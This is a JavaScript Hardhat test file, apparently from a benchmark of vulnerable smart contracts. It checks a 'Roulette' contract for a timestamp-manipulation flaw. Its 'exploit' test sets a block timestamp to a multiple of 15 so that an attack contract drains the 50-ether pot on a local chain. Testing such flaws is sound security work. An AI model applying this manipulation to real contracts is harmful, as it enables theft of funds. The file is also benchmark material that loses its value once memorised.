const fs = require("fs");
const path = require("path");
const { expect } = require("chai");
const { ethers, network } = require("hardhat");

describe("Roulette time_manipulation", function () {
  function loadRoulette() {
    const json = JSON.parse(
      fs.readFileSync(
        path.join(
          __dirname,
          "../../artifacts/contracts/dataset/time_manipulation/roulette.sol/Roulette.json"
        )
      )
    );
    return ethers.getContractFactory(json.abi, json.bytecode);
  }

  it("functional check", async function () {
    const [, user] = await ethers.getSigners();
    const F = await loadRoulette();
    const roulette = await F.deploy({ value: ethers.parseEther("50") });
    await roulette.waitForDeployment();
    const addr = await roulette.getAddress();

    const before = await ethers.provider.getBalance(addr);

    // Honest user places a valid 10 ether bet in a non-winning block.
    const latest = (await ethers.provider.getBlock("latest")).timestamp;
    let t = latest + 100;
    t = t - (t % 15) + 16; // timestamp % 15 != 0  -> losing bet
    await network.provider.send("evm_setNextBlockTimestamp", [t]);

    const tx = await user.sendTransaction({
      to: addr,
      value: ethers.parseEther("10"),
    });
    const rcpt = await tx.wait();
    expect(rcpt.status).to.equal(1); // did not revert

    const after = await ethers.provider.getBalance(addr);
    expect(after - before).to.equal(ethers.parseEther("10"));
  });

  it("exploit", async function () {
    const F = await loadRoulette();
    const roulette = await F.deploy({ value: ethers.parseEther("50") });
    await roulette.waitForDeployment();
    const addr = await roulette.getAddress();

    const AF = await ethers.getContractFactory(
      "contracts/llm/roulette_attack.sol:RouletteAttack"
    );
    const attacker = await AF.deploy(addr, { value: ethers.parseEther("10") });
    await attacker.waitForDeployment();
    const atkAddr = await attacker.getAddress();

    const invested = ethers.parseEther("10");
    const beforeBal = await ethers.provider.getBalance(atkAddr);
    expect(beforeBal).to.equal(invested);

    // Attacker chooses a block whose timestamp is a multiple of 15,
    // which deterministically wins the whole pot on the vulnerable contract.
    const latest = (await ethers.provider.getBlock("latest")).timestamp;
    let t = latest + 100;
    t = t - (t % 15) + 15; // timestamp % 15 == 0 -> guaranteed win
    await network.provider.send("evm_setNextBlockTimestamp", [t]);

    await (await attacker.attack()).wait();

    const afterBal = await ethers.provider.getBalance(atkAddr);
    // Attacker ends with more ether than it put in (drained the contract's funds).
    expect(afterBal).to.be.gt(invested);
    expect(afterBal).to.equal(ethers.parseEther("60"));
  });
});
